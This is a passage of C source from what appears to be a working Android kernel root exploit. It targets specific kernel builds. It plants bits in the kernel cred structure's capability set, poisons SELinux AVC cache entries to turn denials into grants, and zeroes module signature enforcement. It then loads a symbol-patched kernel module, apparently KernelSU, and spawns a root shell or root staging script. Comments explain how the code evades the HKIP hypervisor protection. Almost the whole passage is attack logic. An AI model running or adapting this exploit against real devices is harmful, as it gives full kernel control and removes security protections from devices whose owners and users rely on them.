    Elf64_Ehdr *eh = (Elf64_Ehdr *)buf;
    Elf64_Shdr *sh;
    int i, npatched = 0;

    if (len < (long)sizeof(*eh) || memcmp(eh->e_ident, ELFMAG, 4) != 0)
        return -1;
    if (eh->e_shoff == 0 || eh->e_shnum == 0 ||
        eh->e_shoff + (unsigned long long)eh->e_shnum * eh->e_shentsize >
            (unsigned long long)len)
        return -2;
    sh = (Elf64_Shdr *)(buf + eh->e_shoff);
    for (i = 0; i < eh->e_shnum; i++)
    {
        Elf64_Sym *sym;
        const char *str;
        int n, k;

        if (sh[i].sh_type != SHT_SYMTAB)
            continue;
        if (sh[i].sh_link >= eh->e_shnum)
            continue;
        sym = (Elf64_Sym *)(buf + sh[i].sh_offset);
        str = (const char *)(buf + sh[sh[i].sh_link].sh_offset);
        n = (int)(sh[i].sh_size / sizeof(Elf64_Sym));
        for (k = 0; k < n; k++)
        {
            const char *name;
            size_t j;

            if (sym[k].st_shndx != SHN_UNDEF)
                continue;
            name = str + sym[k].st_name;
            for (j = 0; j < KO_SYM_COUNT; j++)
            {
                if (!strcmp(name, g_ko_syms[j].name))
                {
                    sym[k].st_shndx = SHN_ABS;
                    sym[k].st_value = g_ko_syms[j].addr + slide;
                    npatched++;
                    break;
                }
            }
        }
    }
    return npatched;
}

/*
 * modtest child: command loop driven by the parent.
 *   'S' setuid(0) (if not already euid 0) + report uid/euid/capeff/setuid_ret
 *   'R' status only
 *   'P' + 8-byte slide: patch ko undefined symbols; report count in setuid_ret
 *   'I' init_module(ko) + report rc/errno
 *   'X' exit
 */
static int modtest_child_main(void)
{
    struct child_report rp;
    char cb;
    char *buf = NULL;
    long len = 0;
    int fd = open(MODTEST_KO_PATH, O_RDONLY);

    if (fd >= 0)
    {
        struct stat st;

        if (fstat(fd, &st) == 0 && st.st_size > 0 && st.st_size < (64 << 20))
        {
            len = (long)st.st_size;
            buf = malloc((size_t)len);
            if (buf && read(fd, buf, (size_t)len) == len)
                ;
            else
            {
                free(buf);
                buf = NULL;
                len = 0;
            }
        }
        close(fd);
    }
    logf("[mod] ko len=%ld buf=%p errno=%d\n", len, (void *)buf, errno);

    for (;;)
    {
        if (read(3, &cb, 1) != 1)
            _exit(140);
        if (cb == 'X')
            break;
        memset(&rp, 0, sizeof(rp));
        rp.magic = CHILD_MAGIC;
        if (cb == 'S')
        {
            long su = 0;
            int se = 0;

            if (syscall(SYS_geteuid) != 0)
            {
                errno = 0;
                su = syscall(SYS_setuid, 0);
                se = errno;
            }
            rp.setuid_ret = (int)su;
            rp.setuid_errno = se;
        }
        else if (cb == 'I')
        {
            if (!buf)
            {
                rp.setuid_ret = -9999;
                rp.setuid_errno = EINVAL;
            }
            else
            {
                long rc;
                int se;

                errno = 0;
                rc = syscall(SYS_init_module, buf, (unsigned long)len, MODTEST_UARGS);
                se = errno;
                rp.setuid_ret = (int)rc;
                rp.setuid_errno = se;
                logf("[mod] init_module rc=%ld errno=%d\n", rc, se);
            }
        }
        else if (cb == 'K')
        {
            int fd = -1;
            long r;
            int se;
            struct { unsigned int version, flags, features, uapi; } info;
            long ir = -1;

            memset(&info, 0, sizeof(info));
            errno = 0;
            r = syscall(SYS_reboot, 0xDEADBEEF, 0xCAFEBABE, 0, &fd);
            se = errno;
            logf("[mod] reboot magic ret=%ld fd=%d errno=%d\n", r, fd, se);
            if (fd >= 0)
            {
                errno = 0;
                ir = ioctl(fd, (unsigned long)0x80104b02, &info);
                logf("[mod] ksu get_info ret=%ld ver=%u flags=%#x features=%#x uapi=%u errno=%d\n",
                     ir, info.version, info.flags, info.features, info.uapi, errno);
            }
            rp.setuid_ret = (int)r;
            rp.setuid_errno = fd;
            rp.ruid = (int)info.version;
            rp.reuid = (int)info.flags;
            rp.rsuid = (int)info.features;
            rp.capeff = ((unsigned long long)info.uapi << 32) | (unsigned)ir;
        }
        else if (cb == 'P')
        {
            unsigned long long slide = 0;
            ssize_t got = 0;

            while (got < 8)
            {
                ssize_t r = read(3, ((char *)&slide) + got, 8 - got);

                if (r <= 0)
                    _exit(142);
                got += r;
            }
            if (!buf)
                rp.setuid_ret = -1;
            else
            {
                int np = patch_ko_syms((unsigned char *)buf, len, slide);

                rp.setuid_ret = np;
                logf("[mod] patch ko syms n=%d slide=%#llx\n", np, slide);
            }
        }
        else
        {
            rp.setuid_ret = -8888;
        }
        rp.uid = (int)syscall(SYS_getuid);
        rp.euid = (int)syscall(SYS_geteuid);
        rp.capeff = read_capeff();
        logf("[mod] cmd=%c uid=%d euid=%d capeff=%#llx ret=%d errno=%d\n",
             cb, rp.uid, rp.euid, rp.capeff, rp.setuid_ret, rp.setuid_errno);
        if (write(4, &rp, sizeof(rp)) != (ssize_t)sizeof(rp))
            _exit(141);
    }
    _exit(0);
}

/* print kernel log lines from the trace text buffer (kmsg bridge writes there) */
static int trace_line_interesting(const char *s, size_t len)
{
    static const char *kw[] = {
        "kernelsu", "Unknown symbol", "vermagic", "rejected",
        "disagrees", "version magic", "invalid ELF", "Loading of",
        "Unknown", "taints", "duplicate", "invalid WRITE", "no symbol version",
        "module verification", "No module found", "has no symbols",
        "Internal error", "Oops", "kernel BUG", "Unable to handle",
        "pc :", "Call trace", "Modules linked", "BUG:", "BUG at",
        "Unable to", "code: ", "module_enable_ro", "complete_formation",
        "load_module", "do_init_module", "kallsyms", "panic", "HISEC",
        "hkip", "HKIP", "WARNING", "kobject", "sys_call_table", "init_module",
        "cleanup_module", "kernelsu_init", "kernel panic", "RIP", "pc ", "lr ",
    };

    for (size_t k = 0; k < sizeof(kw) / sizeof(kw[0]); k++)
        if (memmem(s, len, kw[k], strlen(kw[k])))
            return 1;
    return 0;
}

#define DUMP_KEEP 120
static void dump_kmsg_from_trace(int maxlines, int pid)
{
    static int dumped;
    int fd;

    if (dumped)
        return;
    dumped = 1;
    fd = open("/sys/kernel/tracing/trace", O_RDONLY);
    static char keep[DUMP_KEEP][240];
    int nkeep = 0;
    size_t chunk = 1u << 20;
    char *buf;
    char carry[300];
    size_t clen = 0;

    if (fd < 0)
    {
        logf("[!] trace open errno=%d\n", errno);
        return;
    }
    if (maxlines > DUMP_KEEP)
        maxlines = DUMP_KEEP;
    buf = malloc(chunk);
    if (!buf)
    {
        close(fd);
        return;
    }
    for (;;)
    {
        ssize_t n = read(fd, buf, chunk);
        size_t start = 0;
        ssize_t i;

        if (n <= 0)
            break;
        for (i = 0; i < n; i++)
        {
            if (buf[i] != '\n')
                continue;
            {
                char line[280];
                size_t ll;

                if (clen)
                {
                    ll = clen + (size_t)(i - start);
                    if (ll > sizeof(line) - 1)
                        ll = sizeof(line) - 1;
                    memcpy(line, carry, clen);
                    if (ll > clen)
                        memcpy(line + clen, buf + start, ll - clen);
                    line[ll] = 0;
                }
                else
                {
                    ll = (size_t)(i - start);
                    if (ll > sizeof(line) - 1)
                        ll = sizeof(line) - 1;
                    memcpy(line, buf + start, ll);
                    line[ll] = 0;
                }
                clen = 0;
                {
                    char pidpat[32];
                    int take = trace_line_interesting(line, ll);

                    snprintf(pidpat, sizeof(pidpat), "[pid:%d,", pid);
                    if (!take && pid > 0 &&
                        memmem(line, ll, "tracing_mark_write:", 19) &&
                        memmem(line, ll, pidpat, strlen(pidpat)))
                        take = 1;
                    if (take)
                    {
                        snprintf(keep[nkeep % maxlines], sizeof(keep[0]),
                                 "%s", line);
                        nkeep++;
                    }
                }
            }
            start = i + 1;
        }
        if (n > 0 && start < (size_t)n)
        {
            clen = (size_t)n - start;
            if (clen > sizeof(carry) - 1)
                clen = sizeof(carry) - 1;
            memcpy(carry, buf + start, clen);
        }
    }
    close(fd);
    free(buf);
    {
        int cnt = nkeep < maxlines ? nkeep : maxlines;
        int first = nkeep - cnt;

        for (int k = 0; k < cnt; k++)
            logf("[kmsg] %.200s\n", keep[(first + k) % maxlines]);
        logf("[kmsg] total=%d\n", nkeep);
    }
}

/* incremental: dump new lines (by child pid) from the trace text buffer */
static void dump_kmsg_incremental(int pid)
{
    static unsigned long long seen[1024];
    static int seen_n;
    int fd = open("/sys/kernel/tracing/trace", O_RDONLY);
    size_t cap = 6u << 20;
    static char *buf;
    ssize_t n;
    char *p;
    char pidpat[32];
    int printed = 0;

    if (fd < 0)
        return;
    if (!buf)
        buf = malloc(cap);
    if (!buf)
    {
        close(fd);
        return;
    }
    n = read(fd, buf, cap - 1);
    close(fd);
    if (n <= 0)
        return;
    buf[n] = 0;
    snprintf(pidpat, sizeof(pidpat), "[pid:%d,", pid);
    p = buf;
    while (p && *p)
    {
        char *e = strchr(p, '\n');
        size_t len;

        if (e)
            *e = 0;
        len = strlen(p);
        if (len > 0 && strstr(p, "tracing_mark_write:") &&
            ((pid > 0 && strstr(p, pidpat)) ||
             (pid <= 0 && trace_line_interesting(p, len))) && printed < 120)
        {
            unsigned long long h = 1469598103934665603ULL;
            for (size_t i = 0; i < len; i++)
            {
                h ^= (unsigned char)p[i];
                h *= 1099511628211ULL;
            }
            if (h)
            {
                int found = 0;
                for (int i = 0; i < seen_n; i++)
                    if (seen[i] == h) { found = 1; break; }
                if (!found)
                {
                    if (seen_n < 1024)
                        seen[seen_n++] = h;
                    else
                        seen[(printed * 7) & 1023] = h;
                    logf("[km] %.240s\n", p);
                    printed++;
                }
            }
        }
        if (!e)
            break;
        p = e + 1;
    }
}

static int read_report_timeout(int st_fd, struct child_report *rep, int ms)
{
    struct pollfd pf = {.fd = st_fd, .events = POLLIN};

    if (poll(&pf, 1, ms) > 0 &&
        read(st_fd, rep, sizeof(*rep)) == (ssize_t)sizeof(*rep) &&
        rep->magic == CHILD_MAGIC)
        return 0;
    return -1;
}

/*
 * modtest orchestration (parent side):
 *  1. setuid(0) until euid==0: replant cred->cap_effective bit7 if
 *     cap_capable denied; poison the capability avc node (mask 0x10080 =
 *     CAP_SETUID|CAP_SYS_MODULE) if selinux denied.
 *  2. find the new cred (setuid commit), plant cap_effective bit16
 *     (CAP_SYS_MODULE) and verify via child's CapEff.
 *  3. zero sig_enforce.
 *  4. call init_module; on EPERM poison the fresh avc node (system class
 *     module_load, mask 0x20) and retry.
 */
static void modtest_orchestrate(unsigned long long R, pid_t C,
                                unsigned char *raw, int go_fd, int st_fd)
{
    struct child_report rep;
    unsigned long long capnode = 0;
    unsigned long long nc = 0;
    int round;

    /*
     * phase 0: raise avc_cache_threshold (selinux_avc+0, u32) by writing a
     * pointer A there (low 32 bits ~0x8xxxxxxx).  The 8-byte store also
     * lands in the 4-byte padding before avc_cache.slots[] (offset +8).
     * With a huge threshold avc_alloc_node() stops reclaiming nodes, so
     * poisoned avc nodes survive.
     */
    {
        struct plant_res r0;
        int ok = 0;

        for (int a = 0; a < 6 && !ok; a++)
        {
            memset(&r0, 0, sizeof(r0));
            run_plant(SELINUX_AVC_STATIC + g_slide, 1, 2, &r0, raw);
            if (r0.ok)
                ok = 1;
        }
        logf("[+] avc threshold raised ok=%d A=%#llx\n", ok, r0.A);
    }

    /* phase 1: reach euid 0 */
    for (round = 0; round < 40; round++)
    {
        trace_start();
        if (write(go_fd, "S", 1) != 1)
        {
            logf("[-] modtest: S write failed\n");
            goto out;
        }
        if (read_report_timeout(st_fd, &rep, 30000))
        {
            logf("[-] modtest: S report missing\n");
            goto out;
        }
        logf("[+] S#%d uid=%d euid=%d capeff=%#llx ret=%d errno=%d\n",
             round, rep.uid, rep.euid, rep.capeff, rep.setuid_ret,
             rep.setuid_errno);
        if (rep.euid == 0)
            break;
        if (!(rep.capeff & 0x80ULL))
        {
            struct plant_res r;
            int ok = 0;

            logf("[+] cap_eff lacks bit7; replant\n");
            for (int a = 0; a < 12 && !ok; a++)
            {
                memset(&r, 0, sizeof(r));
                run_plant(R + CRED_CAP_EFF_OFF, 1, 2, &r, raw);
                if (r.ok && (r.A & 0x80ULL))
                    ok = 1;
            }
            if (!ok)
            {
                logf("[-] cap_eff replant failed\n");
                goto out;
            }
        }
        else
        {
            unsigned long long nodes[8];
            int nn = find_avc_nodes(raw, (int)C, nodes, 8);
            int done = 0;
            unsigned long long cand = nn > 0 ? nodes[0] : (capnode ? capnode : 0);

            logf("[+] avc nodes n=%d first=%#llx cand=%#llx\n", nn,
                 nn > 0 ? nodes[0] : 0ULL, cand);
            if (cand)
            {
                g_poison_node = cand;
                g_poison_mask = 0x10080u;
                for (int a = 0; a < 16; a++)
                {
                    struct plant_res r4;

                    memset(&r4, 0, sizeof(r4));
                    run_plant(0, 1, 4, &r4, raw);
                    if (r4.ok)
                    {
                        done = 1;
                        capnode = cand;
                        logf("[+] poison capnode=%#llx A=%#llx mask=%#x\n",
                             cand, r4.A, g_poison_mask);
                        break;
                    }
                }
            }
            if (!done)
                logf("[!] no avc node poisoned this round\n");
            if (!cand && !capnode)
            {
                /*
                 * The (sid,sid,capability) avc node already exists from
                 * earlier in the boot (cache hit => no avc_alloc_node event)
                 * and its address is unknown.  Abort this boot; retry after
                 * a reboot (churn via threshold=0 caused an OOM panic).
                 */
                logf("[-] modtest: capability avc node cached already; abort this boot\n");
                goto out;
            }
        }
    }
    if (rep.euid != 0)
    {
        logf("[-] modtest: setuid(0) not reached\n");
        goto out;
    }
    logf("[+] modtest: euid 0 reached (capnode=%#llx)\n", capnode);

    /* phase 2: new cred from the successful S round; cap_effective bit16 */
    nc = find_last_cred_alloc(raw, (int)C);
    logf("[+] modtest newcred=%#llx\n", nc);
    if (!is_kernel_ptr(nc))
    {
        logf("[-] modtest: no new cred in trace\n");
        goto out;
    }
    {
        int ok = 0;

        for (int a = 0; a < 20 && !ok; a++)
        {
            struct plant_res r;

            memset(&r, 0, sizeof(r));
            run_plant(nc + CRED_CAP_EFF_OFF, 1, 2, &r, raw);
            if (!(r.ok && (r.A & (1ULL << 16))))
                continue;
            /* verify via child status report */
            if (write(go_fd, "R", 1) == 1 &&
                read_report_timeout(st_fd, &rep, 5000) == 0)
            {
                logf("[+] capeff verify %#llx\n", rep.capeff);
                if (rep.capeff & (1ULL << 16))
                    ok = 1;
            }
        }
        if (!ok)
        {
            logf("[-] modtest: cap_eff bit16 plant failed\n");
            goto out;
        }
        logf("[+] cap_eff bit16 landed\n");
    }

    /* phase 2.5: patch ko undefined symbols with the runtime KASLR slide */
    {
        unsigned long long sl = g_slide;

        if (write(go_fd, "P", 1) == 1 && write(go_fd, &sl, 8) == 8 &&
            read_report_timeout(st_fd, &rep, 15000) == 0)
            logf("[+] ko symbols patched n=%d\n", rep.setuid_ret);
        else
            logf("[-] ko symbol patch command failed\n");
    }

    /* phase 3: sig_enforce = 0 */
    {
        struct plant_res rs;
        int ok = 0;

        memset(&rs, 0, sizeof(rs));
        for (int a = 0; a < 6 && !ok; a++)
        {
            memset(&rs, 0, sizeof(rs));
            run_plant(SIG_ENFORCE_STATIC + g_slide, 1, 0, &rs, raw);
            if (rs.ok)
                ok = 1;
        }
        if (!ok)
        {
            logf("[-] modtest: sig_enforce plant failed\n");
            goto out;
        }
        logf("[+] sig_enforce zeroed\n");
    }

    /* phase 4: init_module */
    /* shrink the trace ring so kmsg dump after a crash is fast */
    for (round = 0; round < 10; round++)
    {
        wr(TR "/buffer_size_kb", "256");
        trace_start();
        if (write(go_fd, "I", 1) != 1)
        {
            logf("[-] modtest: I write failed\n");
            break;
        }
        {
            int got = 0;

            for (int t = 0; t < 3000 && !got; t++)
            {
                struct pollfd pf = {.fd = st_fd, .events = POLLIN};

                if (poll(&pf, 1, t < 60 ? 0 : 10) > 0)
                {
                    if (read(st_fd, &rep, sizeof(rep)) == (ssize_t)sizeof(rep) &&
                        rep.magic == CHILD_MAGIC)
                        got = 1;
                    break;
                }
                if (t < 60 || (t & 1) == 0)
                    dump_kmsg_incremental(0);
                if (t >= 60)
                    usleep(8000);
            }
            if (!got)
            {
                logf("[-] modtest: I report missing\n");
                usleep(300000);
                dump_kmsg_from_trace(64, (int)C);
                break;
            }
        }
        wr(TR "/buffer_size_kb", "2048");
        dump_kmsg_incremental(0);
        logf("[+] init_module#%d rc=%d errno=%d capeff=%#llx\n", round,
             rep.setuid_ret, rep.setuid_errno, rep.capeff);
        if (rep.setuid_ret == 0)
        {
            logf("[+] MODULE LOADED (rc=0)\n");
            if (write(go_fd, "K", 1) == 1 &&
                read_report_timeout(st_fd, &rep, 15000) == 0)
                logf("[+] ksu test ret=%d fd=%d ver=%d flags=%#x features=%#x uapi=%llu ioctl=%d\n",
                     rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid,
                     rep.rsuid, rep.capeff >> 32, (int)rep.capeff);
            else
                logf("[-] ksu test report missing\n");
            break;
        }
        if (rep.setuid_errno == 8)
            dump_kmsg_from_trace(64, (int)C);
        {
            unsigned long long nodes[8];
            int nn = find_avc_nodes(raw, (int)C, nodes, 8);
            int done = 0;

            logf("[+] post-init avc nodes n=%d errno=%d\n", nn,
                 rep.setuid_errno);
            for (int k = 0; k < nn && k < 4 && !done; k++)
            {
                g_poison_node = nodes[k];
                g_poison_mask = (rep.setuid_errno == 1) ? 0x10080u : 0x20u;
                for (int a = 0; a < 8; a++)
                {
                    struct plant_res r4;

                    memset(&r4, 0, sizeof(r4));
                    run_plant(0, 1, 4, &r4, raw);
                    if (r4.ok)
                    {
                        done = 1;
                        logf("[+] poison node=%#llx A=%#llx mask=%#x\n",
                             nodes[k], r4.A, g_poison_mask);
                        break;
                    }
                }
            }
            if (!done)
                logf("[!] no node poisoned this round; retrying anyway\n");
        }
    }

out:
    write(go_fd, "X", 1);
    logf("[+] modtest orchestrate done\n");
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    /* keep fd 3 open: the parent sends a second byte after poisoning avc */
    if (!strcmp(mode, "modtest"))
        return modtest_child_main();

    /*
     * The parent planted cred->cap_effective (CAP_SETUID in bit 7) without
     * touching uid/euid/suid or cap_permitted, so HKIP still sees a
     * non-root-looking cred.  Call setuid(0) immediately after waking: the
     * parent cleared the trace right before waking us, so the first avc_node
     * this pid allocates is the (sid, sid, capability) denial the parent
     * poisons.  setuid(0) reaches commit_creds() -> hkip_update_xid_root(),
     * which sets this pid's hkip_uid_root_bits bit through hvc (the
     * sanctioned path).  cap_emulate_setxuid() drops cap_effective
     * (new->cap_effective = new->cap_permitted = 0) but the hkip bit stays
     * set and exec by euid 0 grants full caps again.
     */
    errno = 0;
    {
        long su = syscall(SYS_setuid, 0);
        int se = errno;
        int eu = (int)syscall(SYS_geteuid);

        memset(&rep, 0, sizeof(rep));
        rep.magic = CHILD_MAGIC;
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = eu;
        rep.setuid_errno = se;
        logf("[child] woke uid=%d euid=%d setuid(0)=%ld errno=%d\n",
             rep.uid, rep.euid, su, se);
    }
    log_status_caps("child1");
    if (rep.euid != 0)
    {
        /*
         * SELinux's shell domain has no capability rules, so the capable()
         * check is cached as a denial in the avc node for
         * (sid, sid, capability).  Tell the parent what happened and wait
         * for it to overwrite avd.allowed; the parent may need several
         * rounds because a slow plant lets the avc cache reclaim the node.
         */
        int tries = 0;

        while (rep.euid != 0 && tries < 5)
        {
            rep.setuid_ret = -1;
            if (write(4, &rep, sizeof(rep)) != (ssize_t)sizeof(rep))
                _exit(133);
            if (read(3, &ch, 1) != 1)
                _exit(134);
            errno = 0;
            {
                long su = syscall(SYS_setuid, 0);
                int se = errno;
                int eu = (int)syscall(SYS_geteuid);

                rep.uid = (int)syscall(SYS_getuid);
                rep.euid = eu;
                rep.setuid_errno = se;
                logf("[child] setuid(0) retry=%ld errno=%d uid=%d euid=%d\n",
                     su, se, rep.uid, rep.euid);
            }
            tries++;
            if (rep.euid == 0)
                log_status_caps("child2");
        }
    }
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    if (rep.euid != 0)
    {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child setuid(0) failed; cred write did not land or HKIP denied\n");
        _exit(3);
    }

    if (!strcmp(mode, "verify") || !strcmp(mode, "shell"))
    {
        char *const av2[] = {(char *)"", (char *)"post", NULL};
        char *const ep2[] = {(char *)"PATH=/system/bin:/vendor/bin", NULL};

        /* hkip uid-root bit is set and euid is 0: exec gives us
         * cap_permitted/effective = cap_bset (full). */
        execve("/proc/self/exe", av2, ep2);
        logf("[child] post exec failed errno=%d\n", errno);
    }

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        int st = 0;
        pid_t w;

        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w == 0)
        {
            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/ksu_stage.sh", NULL};

            execve("/system/bin/sh", av, envp);
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        _exit(0);
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

/* The fake payload writes fixed-width uid/euid pairs and a five-entry
 * capability block, so only the two cred layouts the profiles ship are safe
 * to synthesize. */
static int fake_layout_supported(void)
{
    if (CRED_UID_OFF == 4)
        return CRED_REQ == 0xb0 && CRED_ALLOC == 0xc0;
    if (CRED_UID_OFF == 8)
        return CRED_REQ == 0xb8 && CRED_ALLOC == 0xc0;
    return 0;
}

static int post_root_main(int modtest)
{
    uid_t ru = 0, eu = 0, su = 0;
    long r;

    logf("[post] start uid=%d euid=%d\n", getuid(), geteuid());
    getresuid(&ru, &eu, &su);
    logf("[post] resuid=%d/%d/%d\n", (int)ru, (int)eu, (int)su);
    log_status_caps("post0");

    if (modtest)
    {
        char *buf = NULL;
        long len = 0;
        int fd = open(MODTEST_KO_PATH, O_RDONLY);

        if (fd >= 0)
        {
            struct stat st;

            if (fstat(fd, &st) == 0 && st.st_size > 0 && st.st_size < (64 << 20))
            {
                len = (long)st.st_size;
                buf = malloc((size_t)len);
                if (buf && read(fd, buf, (size_t)len) == len)
                    ;
                else
                {
                    free(buf);
                    buf = NULL;
                }
            }
            close(fd);
        }
        logf("[post] modtest ko len=%ld buf=%p errno=%d\n", len, (void *)buf, errno);
        if (!buf)
        {
            logf("[-] modtest ko read failed\n");
            _exit(10);
        }

        for (int round = 0; round < 8; round++)
        {
            struct child_report rp;
            char cb;

            /*
             * ready handshake: the parent clears the trace ring after this
             * report, so the ring holds only this attempt's events.
             */
            memset(&rp, 0, sizeof(rp));
            rp.magic = CHILD_MAGIC;
            rp.uid = (int)syscall(SYS_getuid);
            rp.euid = (int)syscall(SYS_geteuid);
            rp.setuid_ret = -7777;
            rp.ruid = round;
            if (write(4, &rp, sizeof(rp)) != (ssize_t)sizeof(rp))
                _exit(141);
            if (read(3, &cb, 1) != 1)
                _exit(142);

            errno = 0;
            {
                long rc = syscall(SYS_init_module, buf, (unsigned long)len, MODTEST_UARGS);
                int se = errno;

                logf("[post] init_module round=%d rc=%ld errno=%d\n", round, rc, se);
                memset(&rp, 0, sizeof(rp));
                rp.magic = CHILD_MAGIC;
                rp.uid = (int)syscall(SYS_getuid);
                rp.euid = (int)syscall(SYS_geteuid);
                rp.setuid_ret = (int)rc;
                rp.setuid_errno = se;
                rp.ruid = round;
                if (write(4, &rp, sizeof(rp)) != (ssize_t)sizeof(rp))
                    _exit(143);
                if (rc == 0)
                {
                    logf("[post] MODULE LOADED rc=0\n");
                    break;
                }
            }
            if (read(3, &cb, 1) != 1)
            {
                logf("[-] modtest parent gone\n");
                break;
            }
        }
        log_status_caps("post1");
        _exit(0);
    }

    errno = 0;
    r = syscall(SYS_setgid, 0);
    logf("[post] setgid(0)=%ld errno=%d\n", r, errno);
    errno = 0;
    r = syscall(SYS_setuid, 0);
    logf("[post] setuid(0)=%ld errno=%d\n", r, errno);
    getresuid(&ru, &eu, &su);
    logf("[post] after resuid=%d/%d/%d\n", (int)ru, (int)eu, (int)su);

    {
        struct child_report rep;
        memset(&rep, 0, sizeof(rep));
        rep.magic = CHILD_MAGIC;
        rep.uid = (int)syscall(SYS_getuid);
        rep.euid = (int)syscall(SYS_geteuid);
        rep.setuid_ret = (int)r;
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
        (void)write(4, &rep, sizeof(rep));
        close(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        char *const av[] = {(char *)"sh", (char *)"-c",
                            (char *)"id; cat /proc/self/attr/current 2>/dev/null; echo ROOT_SHELL_OK",
                            NULL};

        execve("/system/bin/sh", av, envp);
        logf("[post] shell exec failed errno=%d\n", errno);
    }
    return 0;
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;
    char release[128] = {0};

    setvbuf(stdout, NULL, _IONBF, 0);
    /* A helper pipe can lose its reader when the system kills a target. */
    signal(SIGPIPE, SIG_IGN);

    g_kbuild = kbuild_current(release, sizeof(release));
    if (!g_kbuild)
    {
        logf("[-] unsupported kernel: %s\n",
             release[0] ? release : "(uname failed)");
        logf("[-] known builds:\n");
        kbuild_print_supported(stdout);
        return 1;
    }
    if (argc > 1 && !strcmp(argv[1], "build"))
    {
        logf("[+] running kernel: %s\n", release);
        kbuild_dump(g_kbuild, stdout);
        return 0;
    }
    logf("[+] build %s\n", release);
    g_timer_low21 = g_kbuild->timer_site_low21;
    g_copy_low21 = g_kbuild->copy_process_low21;

    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");
    if (argc > 1 && !strcmp(argv[1], "post"))
        return post_root_main(argc > 2 && !strcmp(argv[2], "modtest"));

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "fake"))
        g_fake_stage = 1;
    if (argc > 1 && !strcmp(argv[1], "modtest"))
        g_modtest = 1;
    if (g_fake_stage && !fake_layout_supported())
    {
        logf("[-] fake cred layout not supported: uid=%#x cred=%#llx/%#llx\n",
             CRED_UID_OFF, CRED_REQ, CRED_ALLOC);
        return 1;
    }

    raw = malloc(48u << 20);
    if (!raw)
        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            if (rl.rlim_max < 65536)
                rl.rlim_max = 65536;
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            if (setrlimit(RLIMIT_NOFILE, &rl) != 0)
                logf("[!] setrlimit(RLIMIT_NOFILE) failed: %s\n", strerror(errno));
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    if (g_fake_stage && write_ksu_script() != 0)
    {
        logf("[-] cannot write /data/local/tmp/ksu_stage.sh\n");
        return 1;
    }

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
